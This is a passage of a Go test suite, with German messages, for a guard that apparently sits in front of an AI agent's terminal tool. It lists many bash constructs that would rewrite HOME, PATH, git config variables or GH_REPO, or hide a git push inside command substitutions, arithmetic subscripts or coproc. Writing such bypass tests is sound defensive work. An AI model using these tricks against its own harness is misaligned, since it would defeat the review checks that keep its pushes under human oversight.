		{name: "export XDG_CONFIG_HOME", cmd: "export XDG_CONFIG_HOME=" + evilXdg, want: "XDG_CONFIG_HOME"},
		{name: "export XDG_CONFIG_HOME bare", cmd: "export XDG_CONFIG_HOME", want: "XDG_CONFIG_HOME"},
		{name: "export -n HOME", cmd: "export -n HOME", want: "HOME"},
		{name: "declare -x HOME", cmd: "declare -x HOME=" + evilHome, want: "HOME"},
		{name: "declare HOME", cmd: "declare HOME=" + evilHome, want: "HOME"},
		{name: "declare -x XDG_CONFIG_HOME", cmd: "declare -x XDG_CONFIG_HOME=" + evilXdg, want: "XDG_CONFIG_HOME"},
		{name: "typeset HOME", cmd: "typeset HOME=" + evilHome, want: "HOME"},
		{name: "local XDG_CONFIG_HOME", cmd: "local XDG_CONFIG_HOME=" + evilXdg, want: "XDG_CONFIG_HOME"},
		{name: "readonly HOME", cmd: "readonly HOME=" + evilHome, want: "HOME"},
		{name: "declare -n ref=HOME", cmd: "declare -n ref=HOME", want: "Nameref"},
		{name: "unset HOME", cmd: "unset HOME", want: "HOME"},
		{name: "unset -fv HOME", cmd: "unset -fv HOME", want: "HOME"},
		{name: "unset XDG_CONFIG_HOME", cmd: "unset XDG_CONFIG_HOME", want: "XDG_CONFIG_HOME"},
		{name: "inline HOME echo", cmd: "HOME=" + evilHome + " echo ok", want: "HOME"},
		{name: "inline XDG_CONFIG_HOME ls", cmd: "XDG_CONFIG_HOME=" + evilXdg + " ls", want: "XDG_CONFIG_HOME"},
		{name: "inline GIT_DIR ls", cmd: "GIT_DIR=/tmp/.git ls", want: "GIT_DIR"},
		{name: "env -i echo", cmd: "env -i echo ok", want: "HOME"},
		{name: "env -iv echo", cmd: "env -iv echo ok", want: "HOME"},
		{name: "env -u HOME echo", cmd: "env -u HOME echo ok", want: "HOME"},
		{name: "inline GH_REPO gh pr view", cmd: "GH_REPO=other/repo gh pr view 1", want: "GH_REPO"},
	}

	for _, tc := range blockedCases {
		t.Run(tc.name, func(t *testing.T) {
			before := termCalls.Load()
			res := invokeTerminalTool(t, h.toolsReg, map[string]any{"command": tc.cmd})
			if res.OK == nil || *res.OK || termCalls.Load() != before {
				t.Fatalf("%s (%q) hätte blockiert werden müssen: %+v", tc.name, tc.cmd, res)
			}
			if !strings.Contains(res.Text, tc.want) {
				t.Fatalf("%s (%q) Fehlermeldung %q enthält nicht %q", tc.name, tc.cmd, res.Text, tc.want)
			}
		})
	}

	// Lesendes echo $HOME bleibt erlaubt; unveränderte Umgebung erlaubt weiterhin git push origin HEAD nach Verify.
	for _, cmd := range []string{"echo $HOME", `echo "$HOME"`, "git push origin HEAD"} {
		before := termCalls.Load()
		resOK := invokeTerminalTool(t, h.toolsReg, map[string]any{"command": cmd})
		if resOK.OK == nil || !*resOK.OK || termCalls.Load() != before+1 {
			t.Fatalf("%q ohne HOME-Manipulation hätte bestehen müssen: %+v", cmd, resOK)
		}
	}
}

func TestDeliveryGuardShellBuiltinsAndLoopVarProtection(t *testing.T) {
	h, _, _ := setupPassingCommitReview(t, ModeEnforce)
	var termCalls atomic.Int32
	registerMockTerminalTool(h.toolsReg, &termCalls, nil)
	registerStaticTerminalCwdHook(h.hooks, map[int]string{0: h.repoDir})

	evilDir := t.TempDir()
	blockedCases := []struct {
		name string
		cmd  string
		want string
	}{
		// read
		{name: "read HOME", cmd: "read HOME <<< " + evilDir, want: "HOME"},
		{name: "read -r XDG_CONFIG_HOME", cmd: "read -r XDG_CONFIG_HOME <<< " + evilDir, want: "XDG_CONFIG_HOME"},
		{name: "read multiple vars with PATH", cmd: `read -r foo PATH <<< "a ` + evilDir + `"`, want: "PATH"},
		{name: "read GIT_CONFIG_GLOBAL", cmd: "read -r GIT_CONFIG_GLOBAL <<< " + evilDir, want: "GIT_CONFIG_GLOBAL"},
		{name: "read -a HOME", cmd: "read -a HOME <<< " + evilDir, want: "HOME"},
		{name: "read -ra HOME", cmd: "read -ra HOME <<< " + evilDir, want: "HOME"},
		{name: "read -aHOME glued", cmd: "read -aHOME <<< " + evilDir, want: "HOME"},
		{name: "read -- HOME", cmd: "read -- HOME <<< " + evilDir, want: "HOME"},
		{name: "read HOME array element", cmd: "read 'HOME[0]' <<< " + evilDir, want: "HOME"},
		{name: "read dynamic var", cmd: `read "$VAR" <<< ` + evilDir, want: "dynamisch"},
		{name: "read -a dynamic var", cmd: `read -a "$VAR" <<< ` + evilDir, want: "dynamische"},
		{name: "builtin read HOME", cmd: "builtin read HOME <<< " + evilDir, want: "HOME"},

		// printf -v
		{name: "printf -v HOME", cmd: "printf -v HOME %s " + evilDir, want: "HOME"},
		{name: "printf -vHOME glued", cmd: "printf -vHOME %s " + evilDir, want: "HOME"},
		{name: "printf -v XDG_CONFIG_HOME", cmd: "printf -v XDG_CONFIG_HOME %s " + evilDir, want: "XDG_CONFIG_HOME"},
		{name: "printf -v PATH", cmd: "printf -v PATH %s " + evilDir, want: "PATH"},
		{name: "printf -v GIT_CONFIG_GLOBAL", cmd: "printf -v GIT_CONFIG_GLOBAL %s " + evilDir, want: "GIT_CONFIG_GLOBAL"},
		{name: "printf -v HOME array element", cmd: "printf -v 'HOME[0]' %s " + evilDir, want: "HOME"},
		{name: "printf -v dynamic var", cmd: `printf -v "$VAR" %s ` + evilDir, want: "dynamische"},
		{name: "printf -v glued dynamic var", cmd: `printf -v"$VAR" %s ` + evilDir, want: "dynamische"},
		{name: "printf -v brace dynamic var", cmd: `printf -v${VAR} %s ` + evilDir, want: "dynamische"},
		{name: "printf dynamic flag HOME", cmd: `printf "$OPT" HOME %s ` + evilDir, want: "dynamischer"},
		{name: "printf dynamic glued opt", cmd: `printf "$OPT" /x`, want: "dynamischer"},
		{name: "printf unquoted dynamic opt", cmd: `printf $OPT /x`, want: "dynamischer"},
		{name: "printf dynamic opt after benign -v", cmd: `printf -v out "$OPT" /x`, want: "dynamischer"},

		// mapfile / readarray
		{name: "mapfile HOME", cmd: "mapfile HOME <<< " + evilDir, want: "HOME"},
		{name: "mapfile -t HOME", cmd: "mapfile -t HOME <<< " + evilDir, want: "HOME"},
		{name: "readarray -t XDG_CONFIG_HOME", cmd: "readarray -t XDG_CONFIG_HOME <<< " + evilDir, want: "XDG_CONFIG_HOME"},
		{name: "readarray -t PATH", cmd: "readarray -t PATH <<< " + evilDir, want: "PATH"},
		{name: "mapfile -t GIT_CONFIG_GLOBAL", cmd: "mapfile -t GIT_CONFIG_GLOBAL <<< " + evilDir, want: "GIT_CONFIG_GLOBAL"},
		{name: "mapfile -t dynamic var", cmd: `mapfile -t "$VAR" <<< ` + evilDir, want: "dynamische"},
		{name: "mapfile -t -- HOME", cmd: "mapfile -t -- HOME <<< " + evilDir, want: "HOME"},
		{name: "mapfile -C delivery callback", cmd: `mapfile -C 'git push' -c 1 lines <<< x`, want: "mapfile -C"},

		// getopts
		{name: "getopts HOME", cmd: `getopts ":a:" HOME -a`, want: "HOME"},
		{name: "getopts XDG_CONFIG_HOME", cmd: `getopts "x" XDG_CONFIG_HOME -x`, want: "XDG_CONFIG_HOME"},
		{name: "getopts PATH", cmd: `getopts "x" PATH -x`, want: "PATH"},
		{name: "getopts GIT_CONFIG_GLOBAL", cmd: `getopts "x" GIT_CONFIG_GLOBAL -x`, want: "GIT_CONFIG_GLOBAL"},
		{name: "getopts -- HOME", cmd: `getopts -- "x" HOME -x`, want: "HOME"},
		{name: "getopts dynamic var", cmd: `getopts "x" "$VAR" -x`, want: "dynamische"},

		// for / select Schleifenvariablen & Array-Indizierung
		{name: "for HOME in", cmd: "for HOME in " + evilDir + "; do :; done", want: "HOME"},
		{name: "for XDG_CONFIG_HOME in", cmd: "for XDG_CONFIG_HOME in " + evilDir + "; do :; done", want: "XDG_CONFIG_HOME"},
		{name: "for PATH in", cmd: "for PATH in " + evilDir + "; do :; done", want: "PATH"},
		{name: "for GIT_CONFIG_GLOBAL in", cmd: "for GIT_CONFIG_GLOBAL in " + evilDir + "; do :; done", want: "GIT_CONFIG_GLOBAL"},
		{name: "for HOME positional", cmd: "for HOME; do :; done", want: "HOME"},
		{name: "for dynamic var", cmd: `for $VAR in ` + evilDir + `; do :; done`, want: "dynamische"},
		{name: "nested if for HOME", cmd: "if true; then for HOME in " + evilDir + "; do :; done; fi", want: "HOME"},
		{name: "select HOME in", cmd: "select HOME in " + evilDir + "; do break; done", want: "HOME"},
		{name: "bare HOME array element assign", cmd: "HOME[0]=" + evilDir, want: "HOME"},
		{name: "declare dynamic target", cmd: `declare "$VAR=` + evilDir + `"`, want: "dynamischer"},
	}

	for _, tc := range blockedCases {
		t.Run(tc.name, func(t *testing.T) {
			before := termCalls.Load()
			res := invokeTerminalTool(t, h.toolsReg, map[string]any{"command": tc.cmd})
			if res.OK == nil || *res.OK || termCalls.Load() != before {
				t.Fatalf("%s (%q) hätte blockiert werden müssen: %+v", tc.name, tc.cmd, res)
			}
			if !strings.Contains(res.Text, tc.want) {
				t.Fatalf("%s (%q) Fehlermeldung %q enthält nicht %q", tc.name, tc.cmd, res.Text, tc.want)
			}
		})
	}

	// Harmlose Verwendungen dieser Builtins/Schleifen mit nicht-geschützten Variablen bleiben erlaubt.
	allowedBenign := []string{
		`for item in a b; do echo "$item"; done`,
		`read -r line <<< "hello"`,
		`read -r -p "Name: " user_input`,
		`printf -v out '%s' "$HOME"`,
		`printf -- -v HOME`,
		`printf -- "$OPT" /x`,
		`mapfile -t lines <<< "a"`,
		`readarray -t lines <<< "a"`,
		`getopts ":a:b" opt "$@"`,
		`declare foo="$bar"`,
		`declare -p "$VAR"`,
	}
	for _, cmd := range allowedBenign {
		before := termCalls.Load()
		res := invokeTerminalTool(t, h.toolsReg, map[string]any{"command": cmd})
		if res.OK == nil || !*res.OK || termCalls.Load() != before+1 {
			t.Fatalf("harmloser Befehl %q hätte erlaubt sein müssen: %+v", cmd, res)
		}
	}
}

func TestDeliveryGuardTimeLoopsArithWaitAndCoproc(t *testing.T) {
	h, _, _ := setupPassingCommitReview(t, ModeEnforce)
	var termCalls atomic.Int32
	registerMockTerminalTool(h.toolsReg, &termCalls, nil)
	registerStaticTerminalCwdHook(h.hooks, map[int]string{0: h.repoDir})

	evilDir := t.TempDir()
	blockedCases := []struct {
		name string
		cmd  string
		want string
	}{
		// time vor for / select
		{name: "time for HOME in", cmd: "time for HOME in " + evilDir + "; do :; done", want: "HOME"},
		{name: "time -p for HOME in", cmd: "time -p for HOME in " + evilDir + "; do :; done", want: "HOME"},
		{name: "time for XDG_CONFIG_HOME in", cmd: "time for XDG_CONFIG_HOME in " + evilDir + "; do :; done", want: "XDG_CONFIG_HOME"},
		{name: "time select HOME in", cmd: "time select HOME in " + evilDir + "; do break; done", want: "HOME"},
		{name: "time -p select PATH in", cmd: "time -p select PATH in " + evilDir + "; do break; done", want: "PATH"},
		{name: "time bang for HOME in", cmd: "time ! for HOME in " + evilDir + "; do :; done", want: "HOME"},

		// let
		{name: "let HOME=0", cmd: "let HOME=0", want: "HOME"},
		{name: "let HOME=1", cmd: "let HOME=1", want: "HOME"},
		{name: "let quoted HOME = 0", cmd: `let "HOME = 0"`, want: "HOME"},
		{name: "let XDG_CONFIG_HOME=0", cmd: "let XDG_CONFIG_HOME=0", want: "XDG_CONFIG_HOME"},
		{name: "let PATH+=1", cmd: "let PATH+=1", want: "PATH"},
		{name: "let GIT_CONFIG_GLOBAL=0", cmd: "let GIT_CONFIG_GLOBAL=0", want: "GIT_CONFIG_GLOBAL"},
		{name: "let HOME++", cmd: "let HOME++", want: "HOME"},
		{name: "let ++HOME", cmd: "let ++HOME", want: "HOME"},
		{name: "let HOME array", cmd: "let 'HOME[0]=0'", want: "HOME"},
		{name: "let -- HOME=0", cmd: "let -- HOME=0", want: "HOME"},
		{name: "let dynamic expr", cmd: `let "$EXPR"`, want: "dynamischer"},
		{name: "builtin let HOME=0", cmd: "builtin let HOME=0", want: "HOME"},

		// (( ... )), for (( ... )) und $(( ... ))
		{name: "arith HOME = 0", cmd: "(( HOME = 0 ))", want: "HOME"},
		{name: "arith HOME=0", cmd: "((HOME=0))", want: "HOME"},
		{name: "arith XDG_CONFIG_HOME = 0", cmd: "(( XDG_CONFIG_HOME = 0 ))", want: "XDG_CONFIG_HOME"},
		{name: "arith HOME += 1", cmd: "(( HOME += 1 ))", want: "HOME"},
		{name: "arith HOME++", cmd: "(( HOME++ ))", want: "HOME"},
		{name: "arith ++HOME", cmd: "(( ++HOME ))", want: "HOME"},
		{name: "arith HOME array", cmd: "(( HOME[0] = 0 ))", want: "HOME"},
		{name: "arith comma HOME = 0", cmd: "(( a = 1, HOME = 0 ))", want: "HOME"},
		{name: "arith dynamic var", cmd: "(( $VAR = 0 ))", want: "dynamischer"},
		{name: "time arith HOME = 0", cmd: "time (( HOME = 0 ))", want: "HOME"},
		{name: "for arith HOME = 0", cmd: "for (( HOME = 0 ; 0 ; )); do :; done", want: "HOME"},
		{name: "for arith compact HOME=0", cmd: "for ((HOME=0;0;)); do :; done", want: "HOME"},
		{name: "for arith step HOME = 0", cmd: "for (( i = 0 ; i < 1 ; HOME = 0 )); do :; done", want: "HOME"},
		{name: "for arith dynamic", cmd: "for (( $VAR = 0 ; 0 ; )); do :; done", want: "dynamischer"},
		{name: "time for arith HOME = 0", cmd: "time for (( HOME = 0 ; 0 ; )); do :; done", want: "HOME"},
		{name: "dollar arith HOME = 0", cmd: "echo $(( HOME = 0 ))", want: "HOME"},
		{name: "nested subshell git push", cmd: "((git push) && echo ok)", want: "Subshell"},
		{name: "arith before git push", cmd: "(( 1 == 1 )) && git push", want: "vorgelagertes"},
		{name: "arith ident before git push", cmd: "(( i = 0 )) && git push", want: "Bezeichner"},
		{name: "let ident count", cmd: "let count=1", want: "Bezeichner"},
		{name: "let ident expr", cmd: `let "count = count + 1"`, want: "Bezeichner"},
		{name: "let ident inc", cmd: "let count++", want: "Bezeichner"},
		{name: "arith ident assign", cmd: "(( count = 1 ))", want: "Bezeichner"},
		{name: "arith ident inc", cmd: "(( count++ ))", want: "Bezeichner"},
		{name: "arith read HOME", cmd: "(( HOME == 0 ))", want: "HOME"},
		{name: "for arith ident", cmd: "for (( i = 0 ; i < 3 ; i++ )); do echo \"$i\"; done", want: "Bezeichner"},

		// wait -p
		{name: "wait -p HOME", cmd: "wait -p HOME", want: "HOME"},
		{name: "wait -n -p HOME", cmd: "wait -n -p HOME", want: "HOME"},
		{name: "wait -np HOME", cmd: "wait -np HOME", want: "HOME"},
		{name: "wait -fnp XDG_CONFIG_HOME", cmd: "wait -fnp XDG_CONFIG_HOME", want: "XDG_CONFIG_HOME"},
		{name: "wait -pHOME glued", cmd: "wait -pHOME", want: "HOME"},
		{name: "wait -p PATH", cmd: "wait -p PATH", want: "PATH"},
		{name: "wait -p HOME array", cmd: "wait -p 'HOME[0]'", want: "HOME"},
		{name: "wait -p dynamic var", cmd: `wait -p "$VAR"`, want: "dynamische"},
		{name: "wait dynamic opt", cmd: `wait "$OPT"`, want: "dynamischer"},

		// coproc
		{name: "coproc HOME brace", cmd: "coproc HOME { :; }", want: "HOME"},
		{name: "coproc XDG_CONFIG_HOME brace", cmd: "coproc XDG_CONFIG_HOME { :; }", want: "XDG_CONFIG_HOME"},
		{name: "coproc PATH subshell", cmd: "coproc PATH ( : )", want: "PATH"},
		{name: "coproc GIT_CONFIG_GLOBAL arith", cmd: "coproc GIT_CONFIG_GLOBAL (( 1 ))", want: "GIT_CONFIG_GLOBAL"},
		{name: "coproc dynamic name", cmd: `coproc "$VAR" { :; }`, want: "dynamischer"},
		{name: "coproc git push", cmd: "coproc git push", want: "Subshell"},
		{name: "coproc for HOME", cmd: "coproc for HOME in " + evilDir + "; do :; done", want: "HOME"},
		{name: "time coproc HOME", cmd: "time coproc HOME { :; }", want: "HOME"},
		{name: "coproc named block", cmd: "coproc myproc { echo ok; }", want: "coproc"},
		{name: "coproc simple command", cmd: "coproc sleep 1", want: "coproc"},
	}

	for _, tc := range blockedCases {
		t.Run(tc.name, func(t *testing.T) {
			before := termCalls.Load()
			res := invokeTerminalTool(t, h.toolsReg, map[string]any{"command": tc.cmd})
			if res.OK == nil || *res.OK || termCalls.Load() != before {
				t.Fatalf("%s (%q) hätte blockiert werden müssen: %+v", tc.name, tc.cmd, res)
			}
			if !strings.Contains(res.Text, tc.want) {
				t.Fatalf("%s (%q) Fehlermeldung %q enthält nicht %q", tc.name, tc.cmd, res.Text, tc.want)
			}
		})
	}

	// Harmlose Verwendungen bleiben erlaubt.
	allowedBenign := []string{
		`time for item in a b; do echo "$item"; done`,
		`let "1 + 2"`,
		`(( 1 + 2 == 3 ))`,
		`for (( 0 ; 0 ; 0 )); do :; done`,
		`echo $(( 1 + 2 ))`,
		`wait`,
		`wait -n`,
		`wait -p pid`,
		`wait -- "$pid"`,
	}
	for _, cmd := range allowedBenign {
		before := termCalls.Load()
		res := invokeTerminalTool(t, h.toolsReg, map[string]any{"command": cmd})
		if res.OK == nil || !*res.OK || termCalls.Load() != before+1 {
			t.Fatalf("harmloser Befehl %q hätte erlaubt sein müssen: %+v", cmd, res)
		}
	}
}

func TestDeliveryGuardExtendedArithSubscriptsAndDeclareInt(t *testing.T) {
	h, _, _ := setupPassingCommitReview(t, ModeEnforce)
	var termCalls atomic.Int32
	registerMockTerminalTool(h.toolsReg, &termCalls, nil)
	registerStaticTerminalCwdHook(h.hooks, map[int]string{0: h.repoDir})

	blockedCases := []struct {
		name string
		cmd  string
		want string
	}{
		// [[ ... ]] arithmetische Vergleiche & -v Subskripte
		{name: "cond HOME=0 -eq 0", cmd: "[[ HOME=0 -eq 0 ]]", want: "HOME"},
		{name: "cond HOME=5 -eq 5", cmd: "[[ HOME=5 -eq 5 ]]", want: "HOME"},
		{name: "cond 0 -eq HOME=0", cmd: "[[ 0 -eq HOME=0 ]]", want: "HOME"},
		{name: "cond XDG_CONFIG_HOME=0 -eq 0", cmd: "[[ XDG_CONFIG_HOME=0 -eq 0 ]]", want: "XDG_CONFIG_HOME"},
		{name: "cond HOME+=1 -ne 0", cmd: "[[ HOME+=1 -ne 0 ]]", want: "HOME"},
		{name: "cond ++HOME -gt 0", cmd: "[[ ++HOME -gt 0 ]]", want: "HOME"},
		{name: "cond HOME++ -ge 0", cmd: "[[ HOME++ -ge 0 ]]", want: "HOME"},
		{name: "cond HOME[0]=0 -lt 1", cmd: "[[ HOME[0]=0 -lt 1 ]]", want: "HOME"},
		{name: "cond quoted HOME = 0 -le 0", cmd: `[[ "HOME = 0" -le 0 ]]`, want: "HOME"},
		{name: "cond dynamic -eq", cmd: "[[ $EXPR -eq 0 ]]", want: "dynamischer"},
		{name: "cond and HOME=0", cmd: "[[ 1 -eq 1 && 0 -eq HOME=0 ]]", want: "HOME"},
		{name: "cond or grouped not HOME=5", cmd: "[[ 1 -eq 0 || ( ! 0 -eq HOME=5 ) ]]", want: "HOME"},
		{name: "if cond HOME=0", cmd: "if [[ HOME=0 -eq 0 ]]; then :; fi", want: "HOME"},
		{name: "time cond HOME=0", cmd: "time [[ HOME=0 -eq 0 ]]", want: "HOME"},
		{name: "cond -v subscript HOME=0", cmd: "[[ -v a[HOME=0] ]]", want: "HOME"},
		{name: "cond -v dynamic", cmd: `[[ -v "$VAR" ]]`, want: "dynamischer"},
		{name: "test -v subscript HOME=0", cmd: "test -v 'a[HOME=0]'", want: "HOME"},
		{name: "bracket -v subscript HOME=0", cmd: "[ -v 'a[HOME=0]' ]", want: "HOME"},
		{name: "cond before git push", cmd: "[[ 1 -eq 1 ]] && git push", want: "vorgelagertes"},

		// Array-Subskripte bei Zuweisungen, Expansionen und Builtins
		{name: "assign subscript HOME=0", cmd: "a[HOME=0]=1", want: "HOME"},
		{name: "assign subscript HOME=5", cmd: "a[HOME=5]=1", want: "HOME"},
		{name: "assign append subscript HOME=5", cmd: "a[HOME=5]+=1", want: "HOME"},
		{name: "assign subscript XDG_CONFIG_HOME=0", cmd: "a[XDG_CONFIG_HOME=0]=1", want: "XDG_CONFIG_HOME"},
		{name: "assign single-quoted subscript HOME=5", cmd: "a['HOME = 5']=1", want: "HOME"},
		{name: "assign double-quoted subscript HOME=5", cmd: `a["HOME = 5"]=1`, want: "HOME"},
		{name: "assign nested subscript HOME=0", cmd: "a[b[HOME=0]]=1", want: "HOME"},
		{name: "assign dynamic subscript", cmd: "a[$EXPR]=1", want: "dynamischer"},
		{name: "inline assign subscript before echo", cmd: "a[HOME=5]=1 echo ok", want: "HOME"},
		{name: "inline assign subscript before git push", cmd: "a[HOME=5]=1 git push origin HEAD", want: "HOME"},
		{name: "array literal subscript HOME=0", cmd: "a=([HOME=0]=1)", want: "HOME"},
		{name: "quoted index protected HOME assign", cmd: "HOME['0']=/tmp/evil", want: "HOME"},
		{name: "brace subscript HOME=0", cmd: "echo ${a[HOME=0]}", want: "HOME"},
		{name: "double-quoted brace subscript HOME=0", cmd: `echo "${a[HOME=0]}"`, want: "HOME"},
		{name: "brace length subscript HOME=0", cmd: "echo ${#a[HOME=0]}", want: "HOME"},
		{name: "brace indirect subscript HOME=0", cmd: "echo ${!a[HOME=0]}", want: "HOME"},
		{name: "brace subscript XDG_CONFIG_HOME=0", cmd: "echo ${a[XDG_CONFIG_HOME=0]}", want: "XDG_CONFIG_HOME"},
		{name: "brace dynamic subscript", cmd: "echo ${a[$EXPR]}", want: "dynamischer"},
		{name: "nested brace subscript HOME=0", cmd: "echo ${FOO:-${a[HOME=0]}}", want: "HOME"},
		{name: "brace substring offset HOME=0", cmd: "echo ${x:HOME=0}", want: "HOME"},
		{name: "brace substring length HOME=0", cmd: "echo ${x:0:HOME=0}", want: "HOME"},
		{name: "brace array slice offset HOME=0", cmd: "echo ${a[@]:HOME=0:1}", want: "HOME"},
		{name: "brace substring paren offset HOME=0", cmd: "echo ${x:(HOME=0)}", want: "HOME"},
		{name: "brace substring dynamic offset", cmd: "echo ${x:$OFF}", want: "dynamischer"},
		{name: "brace default assign HOME", cmd: "echo ${HOME:=/tmp/evil}", want: "HOME"},
		{name: "brace default assign XDG_CONFIG_HOME", cmd: ": ${XDG_CONFIG_HOME=/tmp/evil}", want: "XDG_CONFIG_HOME"},
		{name: "legacy dollar bracket arith HOME=0", cmd: "echo $[HOME=0]", want: "HOME"},
		{name: "unset quoted subscript HOME=0", cmd: "unset 'a[HOME=0]'", want: "HOME"},
		{name: "unset unquoted subscript HOME=0", cmd: "unset a[HOME=0]", want: "HOME"},
		{name: "read subscript HOME=0", cmd: "read 'a[HOME=0]' <<< x", want: "HOME"},
		{name: "printf -v subscript HOME=0", cmd: "printf -v 'a[HOME=0]' %s x", want: "HOME"},
		{name: "declare quoted subscript HOME=0", cmd: "declare 'a[HOME=0]=1'", want: "HOME"},
		{name: "declare unquoted subscript HOME=0", cmd: "declare a[HOME=0]=1", want: "HOME"},

		// declare/typeset/local/readonly -i sowie zweistufige Integer-Zuweisungen
		{name: "declare -i x=HOME=0", cmd: "declare -i x=HOME=0", want: "HOME"},
		{name: "typeset -i x=HOME=0", cmd: "typeset -i x=HOME=0", want: "HOME"},
		{name: "local -i x=HOME=0", cmd: "local -i x=HOME=0", want: "HOME"},
		{name: "readonly -i x=HOME=0", cmd: "readonly -i x=HOME=0", want: "HOME"},
		{name: "declare -i x=XDG_CONFIG_HOME=0", cmd: "declare -i x=XDG_CONFIG_HOME=0", want: "XDG_CONFIG_HOME"},
		{name: "declare -i x+=HOME=0", cmd: "declare -i x+=HOME=0", want: "HOME"},
		{name: "declare -ix x=HOME=0", cmd: "declare -ix x=HOME=0", want: "HOME"},
		{name: "declare -i quoted x=HOME=0", cmd: "declare -i 'x=HOME=0'", want: "HOME"},
		{name: "declare -i dynamic rhs", cmd: `declare -i x="$EXPR"`, want: "dynamischer"},
		{name: "declare -i bare", cmd: "declare -i x", want: "-i"},
		{name: "declare -i two-step assign", cmd: "declare -i x; x=HOME=0", want: "-i"},
		{name: "declare -i two-step append", cmd: "declare -i x; x+=HOME=0", want: "-i"},
		{name: "bare assign rhs HOME=0", cmd: "x=HOME=0", want: "HOME"},
		{name: "bare append rhs HOME=0", cmd: "x+=HOME=0", want: "HOME"},
		{name: "bare assign rhs ++HOME", cmd: "x=++HOME", want: "HOME"},
		{name: "export rhs HOME=0", cmd: "export x=HOME=0", want: "HOME"},
		{name: "declare rhs HOME=0", cmd: "declare x=HOME=0", want: "HOME"},
		{name: "cond ident count -lt 10", cmd: "[[ count -lt 10 ]]", want: "Bezeichner"},
		{name: "cond ident HOME -eq 0", cmd: "[[ HOME -eq 0 ]]", want: "HOME"},
		{name: "cond compound ident count -gt 0", cmd: "[[ ( -f a || -f b ) && count -gt 0 ]]", want: "Bezeichner"},
		{name: "assign ident subscript", cmd: "a[i+1]=bar", want: "Bezeichner"},
	}

	for _, tc := range blockedCases {
		t.Run(tc.name, func(t *testing.T) {
			before := termCalls.Load()
			res := invokeTerminalTool(t, h.toolsReg, map[string]any{"command": tc.cmd})
			if res.OK == nil || *res.OK || termCalls.Load() != before {
				t.Fatalf("%s (%q) hätte blockiert werden müssen: %+v", tc.name, tc.cmd, res)
			}
			if !strings.Contains(res.Text, tc.want) {
				t.Fatalf("%s (%q) Fehlermeldung %q enthält nicht %q", tc.name, tc.cmd, res.Text, tc.want)
			}
		})
	}

	// Harmlose Verwendungen bleiben erlaubt.
	allowedBenign := []string{
		`[[ -f /tmp/foo ]]`,
		`[[ -n "$HOME" ]]`,
		`[[ "$FOO" == "bar" ]]`,
		`[[ "$FOO" =~ ^(a|b)$ ]]`,
		`[[ 1 -eq 1 ]]`,
		`[[ 1 -lt 10 ]]`,
		`[[ -v arr[0] ]]`,
		`[[ ( -f a || -f b ) && 1 -gt 0 ]]`,
		`[[ $x == -eq ]]`,
		`[ -n "$HOME" ]`,
		`[ "$n" -eq 0 ]`,
		`test -v 'arr[0]'`,
		`a[0]=foo`,
		`a[1+1]=bar`,
		`a=(foo bar)`,
		`a=([0]=foo [1]=bar)`,
		`echo "${a[0]}"`,
		`echo "${a[@]}"`,
		`echo "${#a[@]}"`,
		`echo "${x:0:5}"`,
		`echo "${x: -1}"`,
		`echo "${HOME:-/tmp}"`,
		`echo "${HOME:0:5}"`,
		`echo '${a[HOME=0]}'`,
		`echo $[1+2]`,
		`FOO="$HOME"`,
		`declare -ip`,
		`declare -a arr`,
	}
	for _, cmd := range allowedBenign {
		before := termCalls.Load()
		res := invokeTerminalTool(t, h.toolsReg, map[string]any{"command": cmd})
		if res.OK == nil || !*res.OK || termCalls.Load() != before+1 {
			t.Fatalf("harmloser Befehl %q hätte erlaubt sein müssen: %+v", cmd, res)
		}
	}
}

func TestDeliveryGuardRecursiveArithAndIndirectBypassProtection(t *testing.T) {
	h, _, _ := setupPassingCommitReview(t, ModeEnforce)
	var termCalls atomic.Int32
	registerMockTerminalTool(h.toolsReg, &termCalls, nil)
	registerStaticTerminalCwdHook(h.hooks, map[int]string{0: h.repoDir})

	blockedCases := []struct {
		name string
		cmd  string
		want string
	}{
		// Rekursive Arithmetik über read, printf -v, dynamische Zuweisung
		{name: "read HOME=0 then dollar arith", cmd: "read y <<< 'HOME=0'; echo $((y))", want: "Bezeichner"},
		{name: "read x HOME=0 then dollar arith", cmd: "read x <<< 'HOME=0'; echo $((x))", want: "Bezeichner"},
		{name: "printf -v HOME=0 then dollar arith", cmd: "printf -v y %s HOME=0; echo $((y))", want: "Bezeichner"},
		{name: "printf -v HOME=0 then double paren", cmd: "printf -v y %s HOME=0; (( y ))", want: "Bezeichner"},
		{name: "cmdsub HOME=0 then cond arith", cmd: "x=$(printf 'HOME=0'); [[ x -eq 0 ]]", want: "Bezeichner"},
		{name: "concat HOME=0 then dollar arith", cmd: `a=HO; b="${a}ME=0"; : $((b))`, want: "Bezeichner"},
		{name: "cond ident y", cmd: "[[ y -eq 0 ]]", want: "Bezeichner"},
		{name: "subscript ident y", cmd: "a[y]=1", want: "Bezeichner"},
		{name: "brace subscript ident y", cmd: "echo ${a[y]}", want: "Bezeichner"},
		{name: "brace slice ident y", cmd: "echo ${x:y:1}", want: "Bezeichner"},
		{name: "legacy dollar bracket ident y", cmd: "echo $[y]", want: "Bezeichner"},
		{name: "let ident y", cmd: "let y", want: "Bezeichner"},
		{name: "for arith ident y", cmd: "for (( y; 0; )); do :; done", want: "Bezeichner"},

		// Indirekte Variablenexpansion ${!...}
		{name: "indirect expansion unquoted", cmd: "echo ${!x}", want: "indirekte Variablenexpansion"},
		{name: "indirect expansion quoted", cmd: `echo "${!x}"`, want: "indirekte Variablenexpansion"},
		{name: "indirect array keys", cmd: "echo ${!arr[@]}", want: "indirekte Variablenexpansion"},
		{name: "indirect array element", cmd: "echo ${!a[0]}", want: "indirekte Variablenexpansion"},
		{name: "nested indirect expansion", cmd: "echo ${FOO:-${!x}}", want: "indirekte Variablenexpansion"},

		// $(, Backticks, [ und ANSI-C in Zuweisungen, read und printf -v
		{name: "assign single-quoted cmdsub subscript and arith", cmd: "x='a[$(git push origin HEAD:main)]'; echo $((x))", want: "Bezeichner"},
		{name: "assign single-quoted cmdsub", cmd: "x='a[$(git push origin HEAD:main)]'", want: "Kommando-Substitution"},
		{name: "assign double-quoted escaped cmdsub", cmd: `x="a[\$(git push origin HEAD:main)]"`, want: "Kommando-Substitution"},
		{name: "assign single-quoted backtick", cmd: "x='a[`git push`]'", want: "Backtick"},
		{name: "assign backtick literal", cmd: "x='`git push`'", want: "Backtick"},
		{name: "assign bracket literal", cmd: "x='a[0]'", want: "Subskript-Zeichen"},
		{name: "assign ansi-c", cmd: "x=$'a[0]'", want: "ANSI-C"},
		{name: "export cmdsub", cmd: "export x='a[$(git push)]'", want: "Kommando-Substitution"},
		{name: "export quoted bracket", cmd: "export 'x=a[0]'", want: "Subskript-Zeichen"},
